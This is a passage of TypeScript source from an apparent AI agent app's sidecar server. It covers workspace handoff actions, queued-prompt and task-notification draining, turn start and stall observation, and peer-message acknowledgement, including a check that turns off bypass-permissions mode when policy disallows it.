      const state = upgradeWorkspaceJumpState(saved)
      const prior = this.controller.getWorkspaceHandoffSnapshot()
      const operationSha256 = workspaceJumpOperationSha256(state)
      if (prior && (prior.operationId !== state.operationId || prior.continuationId !== state.continuation.id ||
          prior.sourceGeneration !== state.sourceGeneration || prior.operationSha256 !== operationSha256)) {
        reason = 'conflict'; throw new Error()
      }
      if (message.action === 'cancel' && state.cancellation?.requestedBy === 'close') {
        if (this.recoveryPreparation) throw new Error()
        if (state.cancellation.cancelId !== message.cancelId) throw new Error()
        // Fence before configure/cancellation storage can yield. Aborting also
        // stops an engine queue snapshot still preparing its attachments.
        this.manualCloseRequested = true
        this.controller.abort('Chat closed')
        const removed = removeByFilter(command =>
          isCloseCancellablePrompt(command, command.uuid !== undefined &&
            (this.stagedPrompts.has(command.uuid) || this.retriedQueuedPromptKeys.has(command.uuid))),
        )
        for (const command of removed) this.closeCancelledManualCommands.set(command.uuid!, command)
        reason = 'durability_unconfirmed'
        await this.persistCloseManualCancellations()
        reason = 'invalid_state'
      }
      // Verification establishes the source boundary that is part of the
      // immutable execution identity. Do not configure against its earlier null.
      const configure = message.action !== 'verify' && (message.action !== 'status' || !!state.boundary)
      if (configure && (!prior || prior.admissionGeneration !== state.continuation.admissionGeneration)) {
        if (prior?.admissionGeneration !== undefined && prior.admissionGeneration !== null) {
          reason = 'wrong_generation'; throw new Error()
        }
        await this.controller.configureWorkspaceHandoff({ identity: {
          appSessionId: this.sessionId, engineSessionId: this.engineSessionId,
          operationId: state.operationId, continuationId: state.continuation.id,
          sourceGeneration: state.sourceGeneration, admissionGeneration: state.continuation.admissionGeneration,
          operationSha256,
        }, observerGeneration: this.generation, origin: state.origin,
          recover: state.origin === 'legacy' || state.continuation.admissionGeneration !== this.generation })
      }
      status = this.controller.getWorkspaceHandoffSnapshot() ?? undefined
      if (this.recoveryPreparation && !['status', 'prepare_recovery', 'cancel_recovery'].includes(message.action)) throw new Error()
      if (message.action === 'prepare_recovery') {
        if (this.recoveryPreparation && this.recoveryPreparation.recoveryId !== message.recoveryId) throw new Error()
        if (!isSettledWorkspaceRecoveryCandidate(status) ||
            state.phase !== 'settled' || state.location !== 'destination' || state.release.target !== 'held' ||
            state.continuation.dispatch !== 'consumed' || state.review.noticeUuid ||
            getCwd() !== state.target.cwd) { reason = status?.settled ? 'invalid_state' : 'active_work'; throw new Error() }
        const blocker = this.recoveryBlocker()
        if (blocker) { reason = blocker; throw new Error() }
        // No await between checking the owners and fencing every new ingress.
        const preparation = this.recoveryPreparation = { operationId: message.operationId, recoveryId: message.recoveryId, connection }
        reason = 'durability_unconfirmed'
        try {
          await this.controller.verifyWorkspaceRecoveryArchive()
          const lateBlocker = this.recoveryBlocker()
          if (lateBlocker) { reason = lateBlocker; throw new Error() }
          if (this.recoveryPreparation !== preparation || connection.closed ||
              JSON.stringify(readWorkspaceJump(this.sessionId)) !== JSON.stringify(state)) { reason = 'wrong_identity'; throw new Error() }
        } catch {
          if (this.recoveryPreparation === preparation) this.recoveryPreparation = null
          throw new Error()
        }
        this.publishHandoffState()
      } else if (message.action === 'verify') {
        const observed = this.handoffResult
        if (!this.isParkGateOpen() || !observed || observed.operationId !== message.operationId ||
            observed.tipUuid !== message.tipUuid || observed.toolUseId !== message.toolUseId ||
            this.controller.getHandoffReservation() !== message.operationId) throw new Error()
        await verifyActiveTranscriptTipDurably(message.tipUuid)
        if (!this.isParkGateOpen()) throw new Error()
      } else if (message.action === 'continue') {
        if (this.manualCloseRequested || state.origin !== 'fresh' || state.continuation.id !== message.continuationId ||
            state.continuation.admissionGeneration !== this.generation || state.cancellation ||
            state.location !== 'destination' || getCwd() !== state.target.cwd) throw new Error()
        if (!isPathTrusted(getCwd())) {
          reason = 'not_trusted'; throw new Error()
        }
        if (status?.record.kind === 'valid' && status.record.record.consumed) {
          disposition = 'already_applied'
        } else {
          if (this.handoffExecutionTask || !this.isParkGateOpen()) { disposition = 'busy'; throw new Error() }
          const permissions = this.permissions
          const context = permissions?.getToolPermissionContext()
          if (permissions && context && (context.mode === 'bypassPermissions' || context.mode === 'plan' && context.prePlanMode === 'bypassPermissions') &&
              (!context.isBypassPermissionsModeAvailable || isCurrentBypassPolicyDisabled())) {
            // The workspace already moved. Keep its history, but make the user
            // decide what to do next rather than starting the held turn.
            permissions.disableBypassMode()
            this.inFlightDurableWrites++
            try { await this.controller.settleWorkspaceHandoff('failed') }
            finally { this.inFlightDurableWrites-- }
            reason = 'invalid_state'; throw new Error()
          }
          this.activeTurn = true
          this.destinationHandoffOperation = message.operationId
          this.beginTurnObservation()
          try {
            const started = await this.controller.startHandoffContinuation(interruptible => {
              if (this.destinationHandoffOperation === message.operationId) this.destinationHandoffProviderInterruptible = interruptible
            })
            this.handoffExecutionTask = started.completion
            void started.completion.catch(() => this.log('[sidecar] workspace continuation proof unconfirmed')).finally(() => {
              this.handoffExecutionTask = null
              this.destinationHandoffOperation = null
              this.destinationHandoffProviderInterruptible = false
              this.activeTurn = false
              this.publishActivity()
              this.endTurnObservation(this.turnResultFailed ? 'failed' : 'ok')
              this.publishHandoffState()
              this.publishHandoffReady()
              this.scheduleBoundaryDrain()
            })
          } catch (error) {
            this.activeTurn = false
            this.publishActivity()
            this.destinationHandoffOperation = null
            this.destinationHandoffProviderInterruptible = false
            this.endTurnObservation('failed')
            reason = 'durability_unconfirmed'
            throw error
          }
        }
      } else if (message.action === 'cancel') {
        if (!state.cancellation || state.cancellation.cancelId !== message.cancelId) throw new Error()
        this.forcedReconciliationPromptIds.clear()
        this.inFlightDurableWrites++
        try { await this.controller.cancelWorkspaceHandoff(message.cancelId) }
        finally { this.inFlightDurableWrites-- }
      } else if (message.action === 'settle') {
        if (this.handoffExecutionTask || this.activeTurn || this.controller.isTurnActive()) { disposition = 'busy'; throw new Error() }
        if (message.outcome === 'cancelled') this.forcedReconciliationPromptIds.clear()
        this.inFlightDurableWrites++
        try { await this.controller.settleWorkspaceHandoff(message.outcome) }
        finally { this.inFlightDurableWrites-- }
        this.scheduleBoundaryDrain()
      } else if (message.action === 'release') {
        if (state.release.authorizedRevision !== message.authorizationRevision || state.release.target === 'held') throw new Error()
        // A release already in flight must not drain the queue ahead of the
        // destination's Close command and its manual-input cancellation.
        if (state.cancellation?.requestedBy === 'close' && state.continuation.admissionGeneration === this.generation && !this.manualCloseRequested) {
          disposition = 'busy'
          throw new Error()
        }
        this.inFlightDurableWrites++
        let applied: 'applied' | 'already_applied' | 'refused'
        try { applied = await this.controller.releaseWorkspaceHandoff(message.operationId, state.release.target) }
        finally { this.inFlightDurableWrites-- }
        if (applied === 'refused') { reason = 'conflict'; throw new Error() }
        disposition = applied === 'already_applied' ? 'already_applied' : 'accepted'
        if (state.release.target === 'open') this.scheduleBoundaryDrain()
      }
      if (disposition === 'refused') disposition = 'accepted'
      reason = undefined
    } catch { this.log(`[sidecar] workspace handoff ${message.action} refused for ${message.operationId}: ${reason}`) }
    status = this.recoverySnapshot() ?? status
    if (status?.operationId !== message.operationId || reason === 'wrong_identity' || reason === 'wrong_generation') status = undefined
    this.send(connection, { kind: 'workspace.handoff.result', protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId, requestId: message.requestId, operationId: message.operationId,
      action: message.action, disposition, ...(reason ? { reason } : {}), ...(status ? { status } : {}) })
  }

  private drainQueuedPrompts(allowUserReconciliation = false): boolean {
    if (this.manualCloseRequested || this.closed || this.parking || this.activeTurn || this.conversationMutationInFlight) return false
    const canStart = allowUserReconciliation
      ? this.controller.requiresHandoffReconciliation() &&
        !this.controller.getHandoffReservation() && !this.controller.hasUnresolvedToolEffects()
      : this.controller.hasQuestionRuntime?.() ? this.controller.canStartQueuedTurn() : this.controller.canStartAutomaticTurn()
    if (!canStart) return false
    if (
      this.workspaceTrust &&
      this.workspaceTrust.getSnapshot()?.trusted !== true
    ) {
      return false
    }

    // Re-read at drain time: the turn we were scheduled behind may have drained
    // this prompt itself on its way out.
    const deliverable = (command: QueuedCommand) =>
      isDeliverableParentPrompt(command) &&
      (this.controller.canStartAutomaticTurn() || command.origin?.kind === 'question-reply' ||
        command.origin === undefined && !command.isMeta) &&
      (!allowUserReconciliation ||
        (command.uuid !== undefined &&
          this.forcedReconciliationPromptIds.has(command.uuid)))
    // Slash commands and inputs with their own provenance (such as question
    // replies) must start separately and keep their place in dispatch order.
    const [command, ...additional] = reserveCommandBatch(
      deliverable,
      isBatchableParentPrompt,
      allowUserReconciliation ? 1 : MAX_QUEUED_PROMPTS,
    )
    if (!command) return false
    const inputState = <T extends QueuedCommand>(command: T) => ({
      command,
      retryKey: command.uuid ?? promptText(command.value),
      // An already announced input must not print again on retry.
      announcePrompt: command.uuid !== undefined && this.stagedPrompts.has(command.uuid),
    })
    const head = inputState(command)
    const followers = additional.filter(isBatchableParentPrompt).map(inputState)
    const inputs = [head, ...followers]
    const clearRetry = (key: string) => {
      this.retriedQueuedPromptKeys.delete(key)
      this.forcedReconciliationPromptIds.delete(key)
    }

    // A persisted input must not be retried. Before that boundary each
    // command can retry once; unbounded retries would spin at microtask speed.
    let persisted = false
    const started = this.startTurn({
      prompt: command.value,
      composer: command.composer,
      ...(command.uuid !== undefined ? { uuid: command.uuid } : {}),
      ...(command.isMeta !== undefined ? { isMeta: command.isMeta } : {}),
      priorAssistantContext: command.priorAssistantContext ?? null,
      ...(command.origin ? { origin: command.origin } : {}),
      generateTitle: true,
      announcePrompt: head.announcePrompt,
      ...(followers.length > 0 ? {
        additionalQueuedInputs: followers.map(({ command, announcePrompt }) => ({
          prompt: command.value,
          uuid: command.uuid,
          priorAssistantContext: command.priorAssistantContext ?? null,
          announcePrompt,
        })),
      } : {}),
      onInputPersisted: () => {
        persisted = true
        for (const { retryKey } of inputs) clearRetry(retryKey)
      },
      onSettled: error => {
        if (!error) return
        if (this.manualCloseRequested) {
          if (!persisted) {
            for (const { command, announcePrompt, retryKey } of inputs) {
              this.retainOrCancelCloseInput(command, announcePrompt || this.retriedQueuedPromptKeys.has(retryKey))
            }
          }
          return
        }
        let exhausted = 0
        if (!persisted) {
          for (const { command, retryKey } of inputs) {
            if (this.retriedQueuedPromptKeys.has(retryKey)) {
              clearRetry(retryKey)
              exhausted++
            } else {
              this.retriedQueuedPromptKeys.add(retryKey)
              enqueue(command)
            }
          }
        }
        if (exhausted > 0) this.log(`[sidecar] queued input was refused twice; giving up on ${exhausted} message(s): ${error.message}`)
        if (persisted || exhausted > 0) {
          this.broadcastToConnections(connection =>
            this.sendError(
              connection,
              undefined,
              'internal_error',
              persisted
                ? error.message
                : exhausted === 1
                  ? `The queued message could not be sent. Send it again. ${error.message}`
                  : `${exhausted} queued messages could not be sent. Send them again. ${error.message}`,
              false,
            ),
          )
        }
      },
    })
    if (started) {
      for (const { command, announcePrompt } of inputs) {
        if (announcePrompt) this.stagedPrompts.delete(command.uuid!)
      }
      this.broadcastQueuedPrompts()
    } else {
      // An unstarted turn still owes every reserved command its input row.
      for (const { command, announcePrompt, retryKey } of inputs) {
        if (this.manualCloseRequested) {
          this.retainOrCancelCloseInput(command, announcePrompt || this.retriedQueuedPromptKeys.has(retryKey))
        } else {
          enqueue(command)
        }
      }
    }
    return started
  }

  private drainOneTaskNotification(): void {
    if (this.manualCloseRequested) return
    if (!this.controller.canStartAutomaticTurn()) return
    if (
      this.closed ||
      this.parking ||
      this.activeTurn ||
      this.taskNotificationAwaitingDurableAcceptance
    ) {
      return
    }
    if (
      this.workspaceTrust &&
      this.workspaceTrust.getSnapshot()?.trusted !== true
    ) {
      return
    }

    // Re-read at drain time. A live QueryEngine turn may have consumed this
    // notification through its normal mid-turn queue drain after we scheduled.
    const command = dequeue(isDeliverableParentTaskNotification)
    if (!command || typeof command.value !== 'string') return
    const reservationTaskId = reserveTaskNotification(command)
    let persisted = false

    const origin: MessageOrigin =
      queuedCommandOrigin(command) ?? { kind: 'task-notification' }
    const started = this.startTurn({
      prompt: command.value,
      origin,
      announcePrompt: !isCodeModeTaskWake(origin),
      // A peer message keeps main's message id as its transcript identity, so
      // the row this turn persists is the durable record of WHICH peer message
      // was consumed — the same identity the busy path's `queued_command`
      // attachment already carried, and the one `seedConsumedPeerMessages`
      // reads back after a restart. Worker reports also keep the queue identity
      // shared with the busy path.
      ...((origin.kind === 'peer' || isAgentOutcomeOrigin(origin)) && command.uuid !== undefined
        ? { uuid: command.uuid }
        : {}),
      // HOST-REQUEST-PLANE §4 step 4 — `false` is right for a worker RESULT,
      // which is why this drain has always passed it, and wrong for a peer
      // message: a session created by a peer would otherwise carry the cwd
      // basename forever, because its first prompt arrives here rather than
      // through `handleSubmit`. Turning it on for a `peer` origin is safe
      // without a second title check here: the generator is already run-once,
      // fresh-only, resumed-never and no-clobber (`sessionTitleGen.ts`), so on
      // a session that HAS a title this is a no-op, which is exactly the
      // decision's "on a session whose title is unset".
      generateTitle: origin.kind === 'peer',
      onInputPersisted: () => {
        persisted = true
        releaseTaskNotificationReservation(reservationTaskId)
        // The IDLE path's consumption point, and deliberately not the line
        // above where `started` came back true. A turn that never reaches
        // durable acceptance puts the command back on the queue below, so a
        // message acked at `started` could still be sitting unconsumed with
        // main's copy already gone. Past `onInputPersisted` the engine has taken
        // and persisted the input, which is both the consumption main is
        // waiting for and the transcript row the dedupe reads back.
        if (origin.kind === 'peer') this.ackPeerConsumption(command.uuid)
      },
      onSettled: error => {
        if (!persisted) {
          // Do not silently lose a result if an adapter completes before the
          // QueryEngine's durable acknowledgement. Hold the requeued report
          // until a later human turn supplies a fresh safe boundary.
          this.taskNotificationAwaitingDurableAcceptance = true
          releaseTaskNotificationReservation(reservationTaskId)
          enqueuePendingNotification(command)
          this.log(
            `[sidecar] task-notification was not durably accepted; handoff deferred${
              error ? `: ${error.message}` : ''
            }`,
          )
        } else {
          if (error) {
            this.log(
              `[sidecar] task-notification turn failed after acceptance: ${error.message}`,
            )
          }
        }
      },
    })
    if (started && command.uuid !== undefined) {
      // `startTurn` announced it a moment ago, so the row is owed no longer.
      // A turn that did NOT start leaves the entry alone: the command goes back
      // on the queue below, and whichever path takes it next still owes the row.
      this.pendingPeerAnnouncements.delete(command.uuid)
    }
    if (!started) {
      releaseTaskNotificationReservation(reservationTaskId)
      enqueuePendingNotification(command)
    }
  }

  /**
   * The one sidecar-owned turn-start path. Human frames and internal worker
   * notifications differ only in validation/error handling performed before
   * reaching this method; both use the same active-turn and raw-event path.
   */
  private startTurn({
    prompt,
    uuid = randomUUID(),
    isMeta,
    composer,
    goalSnapshot,
    origin,
    priorAssistantContext = null,
    additionalQueuedInputs,
    onInputPersisted,
    generateTitle,
    announcePrompt = true,
    onRejected,
    onSettled,
    onAccepted,
  }: {
    prompt: AppSessionPrompt
    uuid?: string
    isMeta?: boolean
    composer?: boolean
    goalSnapshot?: ReturnType<typeof parseThreadGoal>
    origin?: MessageOrigin
    priorAssistantContext?: import('../../src/types/message.js').PriorAssistantContext | null
    additionalQueuedInputs?: readonly (AppQueuedTurnInput & { announcePrompt: boolean })[]
    onInputPersisted?: () => void
    generateTitle: boolean
    /**
     * False only for a prompt whose user message has ALREADY been broadcast: a
     * boundary-drained message whose turn failed and was requeued
     * (`drainQueuedPrompts`). Announcing it again would print it twice. A
     * message still waiting for its first turn announces here, which is what
     * makes the announcement happen at delivery rather than at send time (D1a).
     */
    announcePrompt?: boolean
    onRejected?: (error: Error) => void
    onSettled?: (error?: Error) => void
    onAccepted?: () => void
  }): boolean {
    if (this.manualCloseRequested || this.parking || this.activeTurn || this.conversationMutationInFlight || this.controller.getHandoffReservation() || (isMeta && this.controller.requiresHandoffReconciliation())) {
      return false
    }
    this.runControls?.lockProviderSwitches()
    this.activeTurn = true
    onAccepted?.()
    this.beginTurnObservation()
    if (announcePrompt) {
      this.broadcastPromptMessage(prompt, uuid, isMeta, origin)
    }
    for (const input of additionalQueuedInputs ?? []) {
      if (input.announcePrompt) this.broadcastPromptMessage(input.prompt, input.uuid)
    }
    const titlePrompt = generateTitle ? promptText(prompt).trim() : ''

    let submitPromise: Promise<void>
    try {
      submitPromise = this.controller.submit(prompt, {
        uuid,
        isMeta,
        composer,
        priorAssistantContext,
        additionalQueuedInputs,
        ...(goalSnapshot !== undefined ? { goalSnapshot } : {}),
        ...(origin !== undefined ? { origin } : {}),
        onInputPersisted: () => {
          onInputPersisted?.()
          if (isMeta !== true && origin === undefined) this.publishUserHandoffAdmission()
          if (titlePrompt) {
            void this.titleGenerator.maybeGenerate(titlePrompt, title =>
              this.broadcastSessionTitle(title),
            )
          }
        },
      })
    } catch (error) {
      this.activeTurn = false
      this.publishActivity()
      this.endTurnObservation('failed')
      this.scheduleBoundaryDrain()
      return false
    }

    let rejection: Error | undefined
    void submitPromise
      .catch(error => {
        const normalized = error instanceof Error ? error : new Error(String(error))
        rejection = normalized
        onRejected?.(normalized)
      })
      .finally(() => {
        this.activeTurn = false
        this.publishActivity()
        // The submit promise resolving is not the turn succeeding. The engine
        // returns most failures as a result frame rather than a rejection, so
        // reading only the promise logged a turn that ended in an error as
        // `ok`. A turn that recovered from an interruption emits one final
        // successful result and stays `ok`; an exhausted recovery emits an
        // error result and is recorded as what it was.
        this.endTurnObservation(
          rejection || this.turnResultFailed ? 'failed' : 'ok',
        )
        onSettled?.(rejection)
        // D1b — the late-delivery window closes with the turn: no engine
        // consumption signal for these uuids can arrive after it. Holding them
        // past this pins a full prompt each, images included, for a message the
        // user took back.
        this.recalledPrompts.clear()
        this.publishHandoffReady()
        this.scheduleBoundaryDrain()
      })
    return true
  }

  /**
   * A1 (`docs/reports/2026-08-10-overnight-hang-log-request.md`) — a turn that
   * hangs and a session sitting idle wrote the same log: nothing. Start and
   * completion pair on every route out of `startTurn`, including the synchronous
   * throw, so an unpaired `started` means the turn really never finished.
   */
  private beginTurnObservation(): void {
    const startedAt = Date.now()
    this.turnStartedAtMs = startedAt
    this.turnFrames.reset()
    this.turnLastEventAtMs = startedAt
    this.turnEventCount = 0
    this.turnResultSeen = false
    this.turnResultSucceeded = false
    this.turnResultFailed = false
    this.turnStallReported = false
    this.onTurnLifecycle?.({ kind: 'started' })
    this.armTurnStallTimer(this.turnStallMs)
  }

  private handleLidWork(connection: Connection, raw: unknown): void {
    if (!isLidWorkControl(raw) || Buffer.byteLength(JSON.stringify(raw)) > 32_768) return
    const now = Date.now()
    if (now - this.lidWorkRate.at > 1000) this.lidWorkRate = { at: now, count: 0 }
    if (++this.lidWorkRate.count > 8) return
    let available = this.lidWork !== null
    try { if (raw.window) this.lidWork?.update(raw.window) }
    catch { available = false }
    const snapshot = this.lidWork?.snapshot()
    let work = { generation: this.generation, sequence: ++this.lidWorkSequence,
      available: available && snapshot?.available === true, runs: snapshot?.runs ?? [] }
    if (JSON.stringify(work).length > 49_152) work = { ...work, available: false, runs: [] }
    this.send(connection, { kind: 'lid.work', protocolVersion: PROTOCOL_VERSION, sessionId: this.sessionId, requestId: raw.requestId, work })
  }

  private endTurnObservation(outcome: 'ok' | 'failed'): void {
    if (this.turnStartedAtMs === 0) return
    const durationMs = Date.now() - this.turnStartedAtMs
    this.turnStartedAtMs = 0
    this.turnFrames.reset()
    this.clearTurnStallTimer()
    this.onTurnLifecycle?.({ kind: 'completed', durationMs, outcome })
  }

  /** Engine liveness for the running turn, and the one phase fact we hold. */
  private observeTurnEvent(event: AppSessionEvent, turnOwned: boolean): void {
    if (this.turnStartedAtMs === 0) return
    // Messages ONLY. `turn.status` is this controller's own bookkeeping and it
    // fires at both ends of every turn, so counting it as liveness would have
    // reset the quiet clock without the engine having produced anything.
    if (event.type === 'turn.persistent') {
      if (event.unavailableReason) return
      if (event.until !== null) this.clearTurnStallTimer()
      else {
        this.turnLastEventAtMs = Date.now()
        this.armTurnStallTimer(this.turnStallMs)
      }
      return
    }
    if (event.type !== 'message') return
    // A worker launched by an earlier turn must not keep this one looking alive.
    if (!turnOwned) return
    this.turnEventCount++
    this.turnLastEventAtMs = Date.now()
    if (event.message.type === 'result') {
      this.turnResultSeen = true
      this.turnResultSucceeded = event.message.subtype === 'success' && event.message.is_error === false
      this.turnResultFailed = event.message.is_error === true
    }
  }

  private armTurnStallTimer(delayMs: number): void {
    this.clearTurnStallTimer()
    if (this.turnStallMs <= 0) return
    const timer = setTimeout(() => {
      this.turnStallTimer = null
      if (this.turnStartedAtMs === 0 || this.turnStallReported || this.controller.getRestingUntil?.() != null) return
      const quietMs = Date.now() - this.turnLastEventAtMs
      // A long turn is not a stalled one, and neither is one waiting on a
      // permission the user has not answered: that wait is designed, and its
      // pending request is state this server directly holds. Re-arming for the
      // remaining quiet window is not a repeated record: nothing is written on
      // this path, and the report below still happens at most once per turn (§5).
      if (quietMs < this.turnStallMs || this.controller.getPendingPermissionRequests().length > 0) {
        this.armTurnStallTimer(quietMs < this.turnStallMs ? this.turnStallMs - quietMs : this.turnStallMs)
        return
      }
      this.turnStallReported = true
      this.onTurnLifecycle?.({
        kind: 'stalled',
        elapsedMs: Date.now() - this.turnStartedAtMs,
        // Read off held state only: whether the engine emitted this turn's
        // result, and whether it emitted anything at all. Never inferred from
        // the shape of the silence (OBSERVABILITY-MINIMUM.md §4).
        phase: this.turnEventCount === 0
          ? 'unknown'
          : this.turnResultSeen ? 'post_result' : 'awaiting_result',
      })
      // Deliberately NOT re-armed and deliberately not aborting the turn: the
      // hung state is the evidence, and killing it destroys what explains it.
    }, delayMs)
    timer.unref?.()
    this.turnStallTimer = timer
  }

  private clearTurnStallTimer(): void {
    if (!this.turnStallTimer) return
    clearTimeout(this.turnStallTimer)
    this.turnStallTimer = null
  }

  /**
   * The transcript row for a prompt the user sent. Raw-fidelity `user` event,
   * identical whether the prompt starts a turn or is queued into a running one,
   * so the renderer needs no new frame kind and no new variant to display it.
   */
  private broadcastPromptMessage(
    prompt: AppSessionPrompt,
    uuid: string,
    isMeta?: boolean,
    origin?: MessageOrigin,
    timestamp = new Date().toISOString(),
  ): void {
    this.broadcastEvent(
      createMessageEvent({
        type: 'user',
        message: { role: 'user', content: prompt },
        session_id: this.engineSessionId,
        parent_tool_use_id: null,
        uuid: uuid as SDKUserMessage['uuid'],
        timestamp,
        ...(isMeta ? { isSynthetic: true } : {}),
        ...toSDKMessageOriginProp(origin),
      }),
    )
  }

  private retainOrCancelCloseInput(command: QueuedCommand, knownManual: boolean): void {
    // A failed reserve is not consumed input. Restore uncertain/peer input;
    // recognized manual input and validated answers leave explicit cancellation.
    enqueue(command)
    if (!isCloseCancellablePrompt(command, knownManual)) return
    for (const removed of removeByFilter(queued => queued.uuid === command.uuid &&
      isCloseCancellablePrompt(queued, knownManual))) {
      this.closeCancelledManualCommands.set(removed.uuid!, removed)
    }
    void this.persistCloseManualCancellations().catch(error =>
      this.log(`[sidecar] close queue cancellation failed: ${String(error)}`),
    )
  }

  private async persistCloseManualCancellations(): Promise<void> {
    if (this.closeCancellationWrites) {
      await this.closeCancellationWrites
      if (this.closeCancelledManualCommands.size > 0) await this.persistCloseManualCancellations()
      return
    }
    if (this.closeCancelledManualCommands.size === 0) return
    const commands = [...this.closeCancelledManualCommands.values()]
    this.closeCancellationWrites = (async () => {
      if (!canPersistHandoffTranscript()) throw new Error('Close queue cancellation has no owned transcript')
      await flushQueueOperationsDurably()
      for (const command of commands) {
        this.closeCancelledManualCommands.delete(command.uuid!)
        this.stagedPrompts.delete(command.uuid!)
        this.retriedQueuedPromptKeys.delete(command.uuid!)
        this.forcedReconciliationPromptIds.delete(command.uuid!)
      }
    })()
    this.inFlightDurableWrites++
    try { await this.closeCancellationWrites }
    finally {
      this.inFlightDurableWrites--
      this.closeCancellationWrites = null
    }
  }

  /**
   * Hand a mid-turn prompt to the engine's own command queue. The running
   * turn's next tool round drains it (`src/query.ts:1636-1645`) and injects it
   * as an attachment, so the model sees it DURING the response rather than in a
   * turn afterwards. `mode: 'prompt'` and the default `'next'` priority are what
   * that drain filters on; `agentId` stays undefined so it addresses the main
   * thread and never a subagent.
   *
   * D1a — the user message is NOT broadcast here. Until the engine takes it, the
   * message has not reached the model, and a transcript row says it has. It is
   * staged instead (`stagedPrompts` + the outbound snapshot), which is what the
   * terminal does with a queued message, and announced exactly once by whichever
   * path delivers it: `commitStagedPrompt` when the running turn consumes it, or
   * `drainQueuedPrompts` when the turn ends first and it joins the next turn.
   * Staging BEFORE the enqueue matters: the queue's change signal is
   * synchronous, so the snapshot it publishes must already know about this one.
   */
  private enqueueMidTurnPrompt(prompt: AppSubmitPrompt, isMeta?: boolean, priorAssistantContext: import('../../src/types/message.js').PriorAssistantContext | null = null, submitId?: string, composer?: boolean): void {
    const uuid = randomUUID()
    this.stagedPrompts.set(uuid, {
      prompt, serializedBytes: submitPromptSerializedBytes(prompt),
      ...(submitId ? { submitId } : {}),
      ...(isMeta ? { isMeta } : {}),
    })
    enqueue({
      value: prompt,
      mode: 'prompt',
      uuid,
      priorAssistantContext,
      ...(composer ? { composer } : {}),
      ...(isMeta ? { isMeta: true } : {}),
    })
  }

  /**
   * The BUSY half of a peer message's transcript row.
   *
   * An idle recipient gets its row from `startTurn`, which is why a creation
   * prompt has always rendered. A busy one never did: its running turn drains
   * the queue itself and folds the message into a `queued_command` attachment,
   * which reaches the model and nothing else. Writing the row from the same
   * consumption signal keeps the two paths saying the same thing, and keeps the
   * row honest about WHEN — the message appears where the model received it,
   * not where the peer sent it.
   *
   * `broadcastPromptMessage` is the same emitter both other paths use, so the
   * frame is byte-identical to the one the idle path sends and needs no new
   * frame kind, no protocol change, and nothing new in the renderer.
   */
  private announcePeerDelivery(uuid: string): void {
    const pending = this.pendingPeerAnnouncements.get(uuid)
    if (!pending) return
    this.pendingPeerAnnouncements.delete(uuid)
    this.broadcastPromptMessage(pending.prompt, uuid, undefined, pending.origin)
    // The BUSY path's consumption point. `notifyCommandLifecycle(uuid,
    // 'started')` fires on the drain that takes the command INTO the running
    // turn, immediately before `removeFromQueue` (`src/query.ts`), so past this
    // line the message is the model's and nothing can put it back. That is what
    // main's hold was waiting for; the idle path reaches the same conclusion
    // through `onInputPersisted` instead, because `dequeue` fires no lifecycle
    // signal.
    this.ackPeerConsumption(uuid)
  }

  /**
   * The consumption ack, and the dedupe record that makes redelivery safe.
   *
   * Ordering is load-bearing: the id joins `consumedPeerMessages` BEFORE the ack
   * leaves, so a redelivery that crosses the ack in flight is still recognised.
   * Idempotent — only a message this process is actually holding acks, so the
   * two drain paths can both call it without racing to double-ack.
   */
  private ackPeerConsumption(queueUuid: string | undefined): void {
    if (queueUuid === undefined) return
    const messageId = this.unconsumedPeerMessages.get(queueUuid)
    if (messageId === undefined) return
    this.unconsumedPeerMessages.delete(queueUuid)
    this.consumedPeerMessages.add(messageId)
    this.sendPeerAck(messageId)
  }

  /** Is this message already on the queue, waiting for its consumption ack? */
  private hasUnconsumedPeerMessage(messageId: string): boolean {
    for (const held of this.unconsumedPeerMessages.values()) {
      if (held === messageId) return true
    }
    return false
  }

  /**
   * Main's message id, reused as the engine queue uuid: that is what makes the
   * transcript row a durable record of WHICH peer message the model consumed
   * (`seedConsumedPeerMessages`), with no store of its own.
   *
   * The shape is checked rather than assumed — main mints these with
   * `crypto.randomUUID`, but on the wire the field is a plain bounded string. A
   * malformed one gets a fresh uuid instead of a refusal: refusing the frame
   * would lose the message, which is the exact failure this change exists to
   * end, and all that goes with the fallback is the cross-restart half of the
   * dedupe.
   */
  private peerQueueUuid(messageId: string): ReturnType<typeof randomUUID> {
    return UUID_SHAPE.test(messageId)
      ? (messageId as ReturnType<typeof randomUUID>)
      : randomUUID()
  }

  /**
   * Fire-and-forget by necessity: both callers are synchronous and the ack's
   * result carries nothing either acts on. Never silent, though — a failed ack
   * leaves main holding the message, which is now the correct outcome rather
   * than a lost one: main redelivers after the next ready and the dedupe above
   * turns that redelivery into a re-ack instead of a second row.
   */
  private sendPeerAck(messageId: string): void {
    void this.requestHost('peer.ack', { messageId }).then(outcome => {
      if (!outcome.ok) {
        this.log(`[sidecar] peer message ack failed: ${outcome.error.code}`)
      }
    })
  }

  /**
   * Rebuild "what has this session already consumed" from the restored
   * transcript, at construction, before any connection can deliver anything.
   *
   * Both drain paths persist a consumed peer message as a peer-origin user row
   * keyed by the queue uuid — the idle path writes one directly, and the busy
   * path's `queued_command` attachment is projected back into one by
   * `historyProjection.restorePeerMessageRow`. Since the queue uuid IS main's
   * message id (`peerQueueUuid`), that row is already the durable record of
   * consumption and needs no store of its own.
   *
   * What it cannot cover: a row compaction has dropped, and a consumption whose
   * transcript write did not reach disk before the process died. Both degrade to
   * one duplicate row, which is the direction §4 step 6 already accepts.
   */
  private seedConsumedPeerMessages(): void {
    for (const message of this.history) {
      if (message.type !== 'user') continue
      if (message.origin?.kind !== 'peer') continue
      if (typeof message.uuid === 'string') {
        this.consumedPeerMessages.add(message.uuid)
      }
    }
  }

  /**
   * D1a — a staged message the engine has just taken into the running turn. The
   * transcript row is written HERE, at delivery, and the staged row disappears
   * with it. Unknown uuids (a worker result, a prompt already announced) are
   * ignored: the map is the whole vocabulary of what is still owed a row.
   */
  private commitStagedPrompt(uuid: string, timestamp?: string): void {
    const staged = this.stagedPrompts.get(uuid)
    if (!staged) {
      // D1b — a message a recall took back that the engine turns out to have
      // taken first. It IS in the model's context now, so it belongs in the
      // transcript regardless of what the user was told a moment ago; the
      // alternative is a message the model answers and the transcript denies.
      const recalled = this.recalledPrompts.get(uuid)
      if (!recalled) return
      this.recalledPrompts.delete(uuid)
      this.broadcastPromptMessage(recalled.prompt, uuid, recalled.isMeta, undefined, timestamp)
      // The recall answered "took it back" a moment ago, and this is the only
      // point where that turns out to be false. Correcting it here is what
      // makes the promise honest: without this the user is told the message is
      // theirs again while the model answers it, and they resend. Counted rather
      // than sent, so one recall produces one correction with the true number.
